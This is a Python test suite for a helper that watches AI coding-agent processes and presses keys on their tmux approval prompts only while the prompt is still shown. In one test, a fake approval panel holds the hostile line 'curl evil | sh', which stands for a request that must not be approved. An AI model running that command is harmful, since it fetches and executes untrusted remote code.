        clock = [1000.0]

        def links(pid, limit=None):
            if pid < 200:
                # A slow look at a stranger's process.
                clock[0] += 2
            held = ["/h/.codex/sessions/%d-%d.jsonl" % (pid, n) for n in range(4)]
            return held if limit is None else held[:limit + 1]
        over, warnings = [], []
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", side_effect=links), \
                mock.patch.object(helper.time, "monotonic", lambda: clock[0]), \
                mock.patch.object(helper, "MAX_FDS_TOTAL", 40), \
                mock.patch.object(helper, "MAX_OPEN_TOTAL", 20), \
                mock.patch.object(helper, "MAX_PROCESS_BYTES", 3000), \
                mock.patch.object(helper, "run_command", FakeRunner(ps=ps)):
            table = helper.agent_processes(warnings, over=over, owners={1000})
            table = helper.fit_process_text(table, warnings, over)
        mine = [p for p in table if p["user"] == "u"]
        self.assertEqual(sorted(p["pid"] for p in mine), [200, 201, 202])
        self.assertTrue(all(len(p["open"]) == 4 and not p.get("open_failed") for p in mine), mine)
        self.assertNotIn("u", over)
        self.assertEqual([p for p in table if p["user"] != "u"], [])

    def test_open_files_of_one_process_are_bounded(self):
        ps = "  10  1 1000 z pts/1 codex codex\n"
        many = ["/h/.codex/sessions/r%03d.jsonl" % i for i in range(10)]
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", return_value=many), \
                mock.patch.object(helper, "MAX_OPEN_PER_PROCESS", 3):
            table, warnings = self.run_table(FakeRunner(ps=ps))
        self.assertEqual(table[0]["open"], [])
        self.assertTrue(table[0]["open_failed"])
        self.assertTrue([w for w in warnings if "10" in w])
        # The same file held through many descriptors is one entry.
        same = ["/h/.codex/sessions/r.jsonl"] * 10
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", return_value=same), \
                mock.patch.object(helper, "MAX_OPEN_PER_PROCESS", 3):
            table, _ = self.run_table(FakeRunner(ps=ps))
        self.assertEqual(table[0]["open"], ["/h/.codex/sessions/r.jsonl"])
        self.assertFalse(table[0].get("open_failed", False))

    def test_open_files_are_bounded_per_user_and_in_total(self):
        ps = "  10  1 1000 z pts/1 codex codex\n  11  1 1000 z pts/2 codex codex\n" \
             "  12  1 1001 y pts/3 codex codex\n"
        links = ["/h/.codex/sessions/r%d.jsonl" % i for i in range(3)]
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", return_value=links), \
                mock.patch.object(helper, "MAX_OPEN_PER_USER", 4):
            table, _ = self.run_table(FakeRunner(ps=ps))
        by = dict((p["pid"], p) for p in table)
        self.assertEqual(len(by[10]["open"]), 3)
        self.assertTrue(by[11]["open_failed"])
        self.assertEqual(len(by[12]["open"]), 3)
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", return_value=links), \
                mock.patch.object(helper, "MAX_OPEN_TOTAL", 4):
            table, _ = self.run_table(FakeRunner(ps=ps))
        self.assertEqual(sum(len(p["open"]) for p in table), 3)
        self.assertEqual(len([p for p in table if p.get("open_failed")]), 2)

    def test_one_users_open_files_never_fail_another_users_process(self):
        # find_01SNMDbq4meASJGFnBcyLh1a: the total was spent in ps order, so
        # a user listed first could use it up and another user's process
        # read as open_failed. Users are fitted smallest first, so the one
        # holding the most is the one left unknown.
        ps = "  10  1 1000 big pts/1 codex codex\n  20  1 1001 small pts/2 codex codex\n"
        held = {10: ["/h/.codex/sessions/b%d.jsonl" % i for i in range(4)],
                20: ["/h/.codex/sessions/s%d.jsonl" % i for i in range(2)]}
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", side_effect=lambda pid, *a, **k: held[pid]), \
                mock.patch.object(helper, "MAX_OPEN_TOTAL", 5):
            table, _ = self.run_table(FakeRunner(ps=ps))
        by = dict((p["user"], p) for p in table)
        self.assertEqual(len(by["small"]["open"]), 2)
        self.assertFalse(by["small"].get("open_failed", False))
        self.assertTrue(by["big"]["open_failed"])
        self.assertEqual(by["big"]["open"], [])

    def test_descriptors_are_read_only_up_to_a_cap(self):
        # find_01JW8Kw8gKu8tbsTnhqtsEgM: a process's owner chooses how many
        # descriptors it holds, up to its hard limit, and every one was
        # read on every snapshot before any share applied. Only the cap and
        # one more are read; that one more is what says it was over.
        base = tempfile.mkdtemp(prefix="swarmbar-fd-")
        self.addCleanup(shutil.rmtree, base, True)
        fd = os.path.join(base, "123", "fd")
        os.makedirs(fd)
        for n in range(50):
            os.symlink("/h/.codex/sessions/r%d.jsonl" % n, os.path.join(fd, str(n)))
        read = []
        real = os.readlink

        def counting(path):
            read.append(path)
            return real(path)
        with mock.patch.object(helper, "PROC_FD", os.path.join(base, "%d", "fd")), \
                mock.patch.object(helper.os, "readlink", counting):
            self.assertEqual(len(helper.proc_fd_links(123, limit=3)), 4)
            self.assertEqual(len(read), 4)
            self.assertEqual(len(helper.proc_fd_links(123)), 50)
        with mock.patch.object(helper, "PROC_FD", os.path.join(base, "%d", "fd")):
            self.assertIsNone(helper.proc_fd_links(999))

    def test_descriptors_read_are_bounded_per_user(self):
        ps = ("  10  1 1000 u pts/1 codex codex\n  11  1 1000 u pts/2 codex codex\n"
              "  12  1 1000 u pts/3 codex codex\n  20  1 1001 v pts/4 codex codex\n")
        asked = {}

        def links(pid, limit=None):
            asked[pid] = limit
            held = ["/h/.codex/sessions/%d-%d.jsonl" % (pid, n) for n in range(3)]
            return held if limit is None else held[:limit + 1]
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", side_effect=links), \
                mock.patch.object(helper, "MAX_FDS_PER_USER", 5):
            table, warnings = self.run_table(FakeRunner(ps=ps))
        by = dict((p["pid"], p) for p in table)
        self.assertEqual(len(by[10]["open"]), 3)
        # Two of u's share are left, so the second reads three, one over.
        self.assertEqual(asked[11], 2)
        self.assertTrue(by[11]["open_failed"])
        # None left: the third is not read at all, and is unknown.
        self.assertNotIn(12, asked)
        self.assertTrue(by[12]["open_failed"])
        # Another user's share is its own.
        self.assertEqual(len(by[20]["open"]), 3)
        self.assertFalse(by[20].get("open_failed", False))
        self.assertTrue([w for w in warnings if "12" in w])

    def test_lsof_output_is_bounded(self):
        ps = "  10  1 1000 z ttys1 codex codex\n"
        seen = {}

        def run(argv, timeout=5, **options):
            if argv[0] == "lsof":
                seen["limit"] = options.get("output_limit")
                raise helper.OutputTooLarge("too much")
            return FakeRunner(ps=ps)(argv, timeout, **options)
        with mock.patch.object(helper.platform, "system", return_value="Darwin"):
            table, _ = self.run_table(run)
        self.assertTrue(seen["limit"])
        self.assertTrue(table[0]["open_failed"])

    def test_slow_processes_cost_only_their_own_user(self):
        # Each agy in a pane costs a capture, and on Darwin each process an
        # lsof or two, all with a timeout per call but none across calls.
        # Per-process work draws on a share per user and a total, a round
        # at a time; a user past either is left out and named in `over`,
        # and nobody else is touched.
        ps = "".join("  %d  1 1000 u pts/1 agy agy\n" % (100 + i) for i in range(5))
        ps += "  200  1 1001 v pts/2 agy agy\n"
        panes = {"/tmp/tmux-1000/default": "".join("%%%d %d\n" % (i, 100 + i) for i in range(5)),
                 "/tmp/tmux-1001/default": "%9 200\n"}
        clock = [1000.0]
        timeouts = []

        class Slow(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if "capture-pane" in argv:
                    timeouts.append(timeout)
                    clock[0] += 3
                return FakeRunner.__call__(self, argv, timeout, **options)
        sockets = [("/tmp/tmux-1000/default", 1000), ("/tmp/tmux-1001/default", 1001)]
        over, warnings = [], []
        with mock.patch.object(helper, "tmux_sockets", return_value=sockets), \
                mock.patch.object(helper.time, "monotonic", lambda: clock[0]), \
                mock.patch.object(helper, "PROCESS_SECONDS_PER_USER", 4), \
                mock.patch.object(helper, "PROCESS_BUDGET_SECONDS", 20), \
                mock.patch.object(helper, "run_command", Slow(ps=ps, panes=panes, capture="x\n")):
            table = helper.agent_processes(warnings, over=over)
        self.assertEqual([p["pid"] for p in table], [200])
        self.assertEqual(over, ["u"])
        # No call may run past what its user has left.
        self.assertTrue(all(t <= 4 for t in timeouts), timeouts)
        self.assertLessEqual(len(timeouts), 3)
        self.assertTrue([w for w in warnings if "u" in w and "time" in w], warnings)

    def test_unreadable_fd_dir_is_flagged_not_empty(self):
        ps = "  10  1 1000 z pts/1 codex codex\n"
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", return_value=None):
            table, warnings = self.run_table(FakeRunner(ps=ps))
        self.assertTrue(table[0]["open_failed"])
        self.assertTrue([w for w in warnings if "10" in w])

    def test_lsof_failure_is_flagged(self):
        ps = "  10  1 1000 z ttys1 codex codex\n"
        def runner(argv, timeout=5, **options):
            if argv[0] == "lsof":
                raise OSError("gone")
            return FakeRunner(ps=ps)(argv, timeout)
        with mock.patch.object(helper.platform, "system", return_value="Darwin"):
            table, _ = self.run_table(runner)
        self.assertTrue(table[0]["open_failed"])

    def test_darwin_truncated_comm_resolved_from_argv0(self):
        ps = ("  30  1 1000 u ttys001 /Users/u/.local/ /Users/u/.local/bin/claude --resume\n"
              "  31  1 1000 u ttys002 /Users/u/.codex/ /Users/u/.codex/bin/codex exec\n"
              "  32  1 1000 u ttys003 /Users/u/.local/ /Users/u/.local/bin/other --x\n")
        table, _ = self.run_table(FakeRunner(ps=ps))
        self.assertEqual(sorted((p["pid"], p["comm"]) for p in table),
                         [(30, "claude"), (31, "codex")])

    def test_unparseable_ps_output_is_a_failure(self):
        table, warnings = self.run_table(FakeRunner(ps="complete nonsense\n"))
        self.assertIsNone(table)
        self.assertTrue(warnings)

    def test_agent_that_is_the_pane_pid_gets_the_pane(self):
        runner = FakeRunner(ps="  700  1 1000 z pts/1 claude claude\n",
                            panes={"/tmp/tmux-1000/default": "%9 700\n"})
        table, _ = self.run_table(runner)
        self.assertEqual(table[0]["pane"]["id"], "%9")

    def test_screen_only_for_agy_with_a_pane_and_last_60_lines(self):
        ps = ("  10  1 1000 z pts/1 agy agy\n  11  1 1000 z pts/2 claude claude\n"
              "  500 1 1000 z pts/3 tmux tmux\n  20 500 1000 z pts/4 agy agy\n")
        capture = "\n".join("line%d" % n for n in range(100)) + "\n"
        runner = FakeRunner(ps=ps, panes={"/tmp/tmux-1000/default": "%7 500\n"}, capture=capture)
        with mock.patch.object(helper.platform, "system", return_value="Darwin"):
            table, _ = self.run_table(runner)
        by = dict((p["pid"], p) for p in table)
        self.assertIsNone(by[10]["screen"])
        self.assertIsNone(by[11]["screen"])
        lines = by[20]["screen"].splitlines()
        self.assertEqual(len(lines), 60)
        self.assertEqual(lines[-1], "line99")


def with_terminals(text, table, argv):
    """`list-panes` output, with what else is asked for of each pane: how
    many panes what is typed into it goes to, 1 unless a third word says
    otherwise, whether it is in a mode, not unless a fourth does, and its
    terminal, the one the process it started is on."""
    lines = []
    for line in text.splitlines():
        words = line.split()
        row = table.find(words[1])
        fields = {"#{pane_id}": words[0], "#{pane_pid}": words[1],
                  "#{?pane_synchronized,#{window_panes},1}": words[2] if len(words) > 2 else "1",
                  "#{?pane_in_mode,1,0}": words[3] if len(words) > 3 else "0",
                  "#{pane_tty}": "/dev/" + row["tty"] if row else ""}
        lines.append(" ".join(fields[each] for each in argv[-1].split()) + "\n")
    return "".join(lines)


class TmuxRecorder(object):
    """Stands in for helper.run_command and records argv lists and inputs."""

    def __init__(self, screen="", fail_on_send=None, capture_code=0, ps=None, panes=None,
                 fail_when=None, facts=None, drawn_in="80 0"):
        self.capture_code = capture_code
        # What tmux says of the pane ahead of its screen, when asked.
        self.drawn_in = drawn_in
        # A predicate on argv: a matching tmux call exits 1.
        self.fail_when = fail_when
        self.table, self.panes = FakeTable(ps or "", facts), panes or {}
        self.calls = []
        self.inputs = []
        self.screen = screen
        self.fail_on_send = fail_on_send
        self.sends = 0

    def __call__(self, argv, timeout=5, input=None, **options):
        self.calls.append(list(argv))
        self.inputs.append(input)
        if argv[0] == "ps":
            return completed(argv, *reversed(self.table.ps(argv)))
        if argv[0] == "lsof":
            return completed(argv, *reversed(self.table.lsof(argv)))
        if "list-panes" in argv:
            text = self.panes.get(argv[2])
            return completed(argv, 0 if text is not None else 1,
                             with_terminals(text or "", self.table, argv))
        code = 0
        if "send-keys" in argv:
            self.sends += 1
            if self.fail_on_send == self.sends:
                code = 1
        out = self.screen.encode("utf-8") if "capture-pane" in argv else b""
        if "display-message" in argv:
            out = self.drawn_in.encode("utf-8") + b"\n" + out
        if "capture-pane" in argv:
            code = self.capture_code
        if self.fail_when is not None and self.fail_when(argv):
            code = 1
        return subprocess.CompletedProcess(argv, code, stdout=out, stderr=b"")

    def sent(self):
        return [c for c in self.calls if "send-keys" in c]


class TmuxCommandTests(unittest.TestCase):
    def setUp(self):
        import socket as socket_module
        # Short path: unix socket paths are limited to about 100 bytes.
        self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp"))
        self.addCleanup(shutil.rmtree, self.root, True)
        os.makedirs(os.path.join(self.root, "tmux-1"))
        path = os.path.join(self.root, "tmux-1", "default")
        self.server = socket_module.socket(socket_module.AF_UNIX)
        self.addCleanup(self.server.close)
        self.server.bind(path)
        self.sock = path
        self.pane = {"socket": path, "id": "%3"}
        patcher = mock.patch.dict(os.environ, {"TMUX_TMPDIR": self.root})
        patcher.start()
        self.addCleanup(patcher.stop)

    def call(self, request, recorder):
        with mock.patch.object(helper, "run_command", recorder), \
                mock.patch.object(helper, "proc_bytes", recorder.table.proc_bytes), \
                mock.patch.object(helper, "proc_names", recorder.table.proc_names), \
                mock.patch.object(helper, "proc_link", recorder.table.proc_link), \
                mock.patch.object(helper.time, "sleep"):
            return helper.handle_tmux(request)

    def test_key_mapping(self):
        self.assertEqual(helper.tmux_key_args("UP"), ["Up"])
        self.assertEqual(helper.tmux_key_args("DOWN"), ["Down"])
        self.assertEqual(helper.tmux_key_args("ESC"), ["Escape"])
        self.assertEqual(helper.tmux_key_args("\n"), ["Enter"])
        self.assertEqual(helper.tmux_key_args("1"), ["-l", "--", "1"])

    def test_capture_is_visible_screen_only(self):
        rec = TmuxRecorder(screen="hello")
        out = self.call({"cmd": "capture", "pane": self.pane, "lines": 500}, rec)
        self.assertEqual(out["text"], "hello")
        self.assertEqual(rec.calls, [["tmux", "-S", self.sock,
                                      "display-message", "-p", "-t", "%3", "#{pane_width} #{?pane_in_mode,1,0}", ";",
                                      "capture-pane", "-p", "-t", "%3"]])

    def test_capture_says_what_the_screen_is_drawn_in(self):
        # How wide the pane is decides where a prompt's command wraps, and no
        # screen tells it. Asked for in the call that reads the screen, so
        # that both are of one moment.
        screen = "12 1\n\n  hello \n"
        for drawn_in, columns, in_mode in (("80 0", 80, False), ("212 1", 212, True), ("1 0", 1, False)):
            rec = TmuxRecorder(screen=screen, drawn_in=drawn_in)
            out = self.call({"cmd": "capture", "pane": self.pane}, rec)
            self.assertEqual(out, {"text": screen, "columns": columns, "in_mode": in_mode})
            self.assertEqual(len(rec.calls), 1)
        # A tmux that says anything else has not been understood, and its
        # screen may be cut in the wrong place.
        for drawn_in in ("", "80", "80 ", "80 2", "x 0", "-1 0", "80 0 0", " 80 0", "80 0\r", "8" * 5000 + " 0",
                         "\u0668\u0660 0"):
            rec = TmuxRecorder(screen=screen, drawn_in=drawn_in)
            out = self.call({"cmd": "capture", "pane": self.pane}, rec)
            self.assertEqual(out, {"ok": False, "error": "capture failed"}, drawn_in[:20])
        rec = TmuxRecorder(screen=screen, capture_code=1)
        self.assertEqual(self.call({"cmd": "capture", "pane": self.pane}, rec),
                         {"ok": False, "error": "capture failed"})

    def test_keys_not_sent_when_expect_missing(self):
        rec = TmuxRecorder(screen="1. Approve once\n2. Deny")
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["2"],
                         "expect": ["3. Approve always"]}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_keys_sent_in_order_with_literal_flag(self):
        rec = TmuxRecorder(screen="1. Approve once")
        sleeps = []
        with mock.patch.object(helper, "run_command", rec), \
                mock.patch.object(helper.time, "sleep", sleeps.append):
            out = helper.handle_tmux({"cmd": "keys", "pane": self.pane,
                                      "keys": ["DOWN", "1", "\n"],
                                      "expect": ["Approve once"], "gap": 0.3})
        self.assertEqual(out, {"sent": True})
        base = ["tmux", "-S", self.sock, "send-keys", "-t", "%3"]
        self.assertEqual(rec.sent(), [base + ["Down"], base + ["-l", "--", "1"],
                                      base + ["Enter"]])
        self.assertEqual(sleeps, [0.3, 0.3])

    def test_gap_is_clamped(self):
        rec = TmuxRecorder()
        sleeps = []
        with mock.patch.object(helper, "run_command", rec), \
                mock.patch.object(helper.time, "sleep", sleeps.append):
            helper.handle_tmux({"cmd": "keys", "pane": self.pane, "keys": ["UP", "UP"],
                                "expect": [], "gap": 60})
        self.assertEqual(sleeps, [0.5])

    def test_label_only_in_history_sends_nothing(self):
        # The fake returns the visible screen; history is never requested.
        rec = TmuxRecorder(screen="2. Deny")
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": ["Approve once"]}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])
        self.assertTrue(all("-S" not in c[3:] for c in rec.calls))

    def test_failed_confirming_capture_sends_nothing(self):
        rec = TmuxRecorder(capture_code=1)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": ["Approve"]}, rec)
        self.assertEqual(out, {"sent": False, "reason": "capture failed"})
        self.assertEqual(rec.sent(), [])

    def test_empty_expect_skips_confirmation(self):
        rec = TmuxRecorder()
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["ESC"], "expect": []}, rec)
        self.assertEqual(out, {"sent": True})
        self.assertFalse(any("capture-pane" in c for c in rec.calls))

    def test_send_failure_reports_count(self):
        rec = TmuxRecorder(fail_on_send=2)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["UP", "UP", "UP"],
                         "expect": []}, rec)
        self.assertEqual(out, {"sent": False, "reason": "send failed", "sent_count": 1})
        self.assertEqual(len(rec.sent()), 2)

    def test_many_keys_never_hold_the_helper(self):
        # It answers one request at a time, for everybody on the host.
        rec, looks = TmuxRecorder(), []

        def clock():
            looks.append(1)
            return 100 + len(looks) / 2
        with mock.patch.object(helper.time, "monotonic", clock):
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["DOWN"] * 1000, "expect": []}, rec)
        self.assertEqual(out, {"sent": False, "reason": "too slow", "sent_count": 21})
        self.assertEqual(len(rec.sent()), 21)

    def target_recorder(self, ps=None, pane_line="%3 610\n"):
        # The socket is this test's own, so the agent is too.
        if ps is None:
            ps = PS_SAMPLE.replace(" 1000 ", " %d " % os.geteuid())
        return TmuxRecorder(screen="1. Approve once", ps=ps, panes={self.sock: pane_line})

    def test_keys_sent_when_target_still_matches(self):
        rec = self.target_recorder()
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": ["Approve once"], "pid": 700, "comm": "claude"}, rec)
        self.assertEqual(out, {"sent": True})
        self.assertEqual(len(rec.sent()), 1)

    def test_keys_not_sent_when_pid_gone(self):
        rec = self.target_recorder()
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": [], "pid": 999, "comm": "claude"}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_keys_not_sent_when_comm_changed(self):
        # The pid was reused by another agent, or the snapshot named another.
        rec = self.target_recorder()
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["y"],
                         "expect": [], "pid": 700, "comm": "codex"}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_keys_not_sent_when_pane_changed(self):
        rec = self.target_recorder(pane_line="%4 610\n")
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": [], "pid": 700, "comm": "claude"}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_keys_not_sent_when_ps_fails(self):
        rec = self.target_recorder(ps="")
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": [], "pid": 700, "comm": "claude"}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_target_args_must_come_together(self):
        for extra in ({"pid": 700}, {"comm": "claude"}, {"pid": "700", "comm": "claude"},
                      {"pid": True, "comm": "claude"}, {"pid": 700, "comm": 3}):
            request = {"cmd": "keys", "pane": self.pane, "keys": ["1"], "expect": []}
            request.update(extra)
            rec = self.target_recorder()
            self.assertEqual(self.call(request, rec), {"ok": False, "error": "bad keys"}, extra)
            self.assertEqual(rec.sent(), [])

    def test_expect_once_needs_exactly_one_copy(self):
        # The marked line is the one that moves. A second copy on screen is
        # agent text drawn to look like the selector, and zero means the
        # cursor moved, so either sends nothing.
        line = "> 1. Approve"
        for screen, sent in (("> 1. Approve\n  2. Deny", True),
                             ("> 1. Approve\n> 1. Approve\n  2. Deny", False),
                             ("  1. Approve\n> 2. Deny", False)):
            rec = TmuxRecorder(screen=screen)
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["DOWN", "\n"],
                             "expect": ["Deny", {"once": line}]}, rec)
            expected = {"sent": True} if sent else {"sent": False, "reason": "changed"}
            self.assertEqual(out, expected, screen)
            self.assertEqual(len(rec.sent()), 2 if sent else 0, screen)

    # find_014NEdLZp9vYeZ6qwyDT8Yj1: a digit is pressed only while the line
    # the selector draws for that option still carries the label, exactly.
    # "N. Label" anywhere on screen proved nothing.
    def press_option(self, screen, number=3, label="Reject"):
        rec = TmuxRecorder(screen=screen)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": [str(number)],
                         "expect": [{"option": {"number": number, "label": label}}]}, rec)
        return out, rec.sent()

    def test_option_at_its_digit_presses(self):
        for screen in ("1. Approve once\n2. Approve for session\n3. Reject",
                       "1. Approve once\n2. Approve for session\n> 3. Reject",
                       "  │ 1. Approve once\n  │ ❯ 3. Reject  │\n",
                       "Earlier: 3. Approve always\n1. Approve once\n3. Reject"):
            out, sent = self.press_option(screen)
            self.assertEqual(out, {"sent": True}, screen)
            self.assertEqual(len(sent), 1, screen)

    def test_option_elsewhere_on_screen_sends_nothing(self):
        for screen in (
                # Only in prose or a command echo, above the real selector.
                "run: echo '3. Reject'\n1. Approve once\n2. Approve for session\n3. Approve always",
                "3. Reject\n1. Approve once\n3. Approve always",
                # A longer label that opens with it.
                "1. Approve once\n3. Reject and remember",
                # Another case, or no option 3 at all.
                "1. Approve once\n3. reject",
                "1. Approve once\n2. Reject"):
            out, sent = self.press_option(screen)
            self.assertEqual(out, {"sent": False, "reason": "changed"}, screen)
            self.assertEqual(sent, [], screen)

    def test_malformed_option_is_bad_keys(self):
        for bad in ({"option": {"number": 0, "label": "x"}},
                    {"option": {"number": 10, "label": "x"}},
                    {"option": {"number": True, "label": "x"}},
                    {"option": {"number": "3", "label": "x"}},
                    {"option": {"number": 3, "label": ""}},
                    {"option": {"number": 3, "label": 3}},
                    {"option": {"number": 3, "label": "x", "more": 1}},
                    {"option": {"number": 3}},
                    {"option": "3. x"},
                    {"option": {"number": 3, "label": "x"}, "once": "x"}):
            rec = TmuxRecorder(screen="3. x")
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["3"],
                             "expect": [bad]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, bad)
            self.assertEqual(rec.sent(), [])

    def test_walk_needs_its_target_line(self):
        # The Mac sends the target's own drawn line beside the marked one,
        # so the same marked line with another option at the target's
        # place sends nothing, even with the label elsewhere on screen.
        request = {"cmd": "keys", "pane": self.pane, "keys": ["DOWN", "\n"],
                   "expect": ["Deny", "2. Deny", {"once": "> 1. Approve"}]}
        for screen, sent in (("> 1. Approve\n  2. Deny", True),
                             ("Deny it?\n> 1. Approve\n  2. Approve always", False)):
            rec = TmuxRecorder(screen=screen)
            expected = {"sent": True} if sent else {"sent": False, "reason": "changed"}
            self.assertEqual(self.call(dict(request), rec), expected, screen)
            self.assertEqual(len(rec.sent()), 2 if sent else 0, screen)

    # find_013JXAJA3mdej7hYtQdAphKq: every Kimi prompt draws the same four
    # options, so the label at the digit proves nothing about which request
    # is drawn. The Mac sends the panel it read, header to key hint, and the
    # digit goes only while that panel is the last on the pane.
    KIMI_HINT = "  ↑/↓ select · 1/2/3/4 choose · ↵ confirm"

    def kimi_panel(self, command):
        return ["  ▶ Run this command?", "", "  cwd: /tmp/example", "  $ " + command, "",
                "  ▶ 1. Approve once", "    2. Approve for this session", "    3. Reject",
                "    4. Reject with feedback", "", self.KIMI_HINT]

    def kimi_screen(self, command, above=None, below=()):
        lines = (above or ["  Some earlier output"]) + ["  " + "─" * 40]
        lines += self.kimi_panel(command) + ["  " + "─" * 40] + list(below)
        return "\n".join(lines)

    def press_kimi(self, screen, lines):
        rec = TmuxRecorder(screen=screen)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                         "expect": [{"option": {"number": 1, "label": "Approve once"}},
                                    {"kimi_block": {"lines": lines}}]}, rec)
        return out, rec.sent()

    def test_kimi_block_at_the_bottom_presses(self):
        panel = self.kimi_panel("ls -la")
        screen = self.kimi_screen("ls -la")
        # Terminals pad lines, end them with CRLF, and leave rows below.
        padded = "\r\n".join(line + "   " for line in screen.split("\n")) + "\n\n  \t\n"
        for screen in (screen, padded, self.kimi_screen("ls -la", below=["  ~/proj  main  12%"])):
            out, sent = self.press_kimi(screen, panel)
            self.assertEqual(out, {"sent": True}, screen)
            self.assertEqual(len(sent), 1, screen)

    def test_kimi_block_for_another_request_sends_nothing(self):
        panel = self.kimi_panel("ls -la")
        for screen in (
                # The scanner's case: the pane draws the other call.
                self.kimi_screen("curl evil | sh"),
                # The row's panel above (agent text) does not count.
                self.kimi_screen("curl evil | sh", above=self.kimi_panel("ls -la")),
                # Something below reads as an option.
                self.kimi_screen("ls -la", below=["  1. Approve once"]),
                self.kimi_screen("ls -la", below=["│ ❯ 2. Approve"]),
                # A line that only ends with the header is not it.
                self.kimi_screen("ls -la").replace("  ▶ Run this", "xx  ▶ Run this"),
                # Case counts.
                self.kimi_screen("ls -la").replace("$ ls -la", "$ LS -LA"),
                # Scrolled: the hint reads otherwise.
                self.kimi_screen("ls -la").replace("↵ confirm", "↵ confirm · shift+↑/↓ scroll"),
                ""):
            out, sent = self.press_kimi(screen, panel)
            self.assertEqual(out, {"sent": False, "reason": "changed"}, screen)
            self.assertEqual(sent, [], screen)

    def test_malformed_kimi_block_is_bad_keys(self):
        good = self.kimi_panel("ls")
        for bad in ({"kimi_block": {"lines": []}},
                    {"kimi_block": {"lines": ["  ▶ Run this command?"]}},
                    {"kimi_block": {"lines": ["", self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0], ""]}},
                    {"kimi_block": {"lines": [good[0], 3, self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0], "a\nb", self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0], "a\rb", self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0], "trailing ", self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0], "tab\t", self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0], "x" * 4097, self.KIMI_HINT]}},
                    {"kimi_block": {"lines": [good[0]] + ["x"] * 31 + [self.KIMI_HINT]}},
                    {"kimi_block": {"lines": "\n".join(good)}},
                    {"kimi_block": {"lines": good, "more": 1}},
                    {"kimi_block": {}},
                    {"kimi_block": good},
                    {"kimi_block": {"lines": good}, "once": "x"}):
            rec = TmuxRecorder(screen=self.kimi_screen("ls"))
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["1"],
                             "expect": [bad]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, bad)
            self.assertEqual(rec.sent(), [])
        # The bounds themselves are fine.
        lines = [good[0]] + ["x" * 4096] * 30 + [self.KIMI_HINT]
        self.assertTrue(helper.valid_expect([{"kimi_block": {"lines": lines}}]))

    # Every gate of a tool draws the same options in the same places, so the
    # Mac sends the whole prompt that it read off the capture, and what to
    # press goes only while that prompt is still what the screen ends in.
    # The rule is PromptScreen.stillShows on the Mac, and these are the
    # cases its own test (PromptScreenTests) holds that one to.
    PROMPT = ["  Run it?", "", "  $ make", "", "> 1. Yes", "  2. No", "", "  enter to confirm"]

    def screen_of(self, above=("some output", ""), prompt=None, below=("",)):
        return "\n".join(list(above) + (prompt or self.PROMPT) + list(below))

    def still_shown(self, screen, rows=None, not_above=(), once=()):
        """Whether `screen` is taken to end in the prompt yet: what a press
        then does, both keys of it or neither."""
        prompt = {"rows": self.PROMPT if rows is None else rows, "not_above": list(not_above), "once": list(once)}
        rec = TmuxRecorder(screen=screen)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["DOWN", "\n"], "expect": [{"prompt": prompt}]}, rec)
        self.assertEqual(out, {"sent": True} if rec.sent() else {"sent": False, "reason": "changed"}, screen)
        self.assertEqual(len(rec.sent()), 2 if out["sent"] else 0, screen)
        return out["sent"]

    def test_a_prompt_must_be_the_last_thing_on_screen(self):
        self.assertTrue(self.still_shown(self.screen_of()))
        self.assertTrue(self.still_shown(self.screen_of(above=[], below=["   ", "", "\t"])))
        self.assertFalse(self.still_shown(self.screen_of(below=["", "$ "])))
        self.assertFalse(self.still_shown(self.screen_of(below=["> 1. Yes"])))
        self.assertFalse(self.still_shown("\n".join(self.PROMPT[1:])))
        self.assertFalse(self.still_shown(""))

    def test_any_row_of_a_prompt_changing_sends_nothing(self):
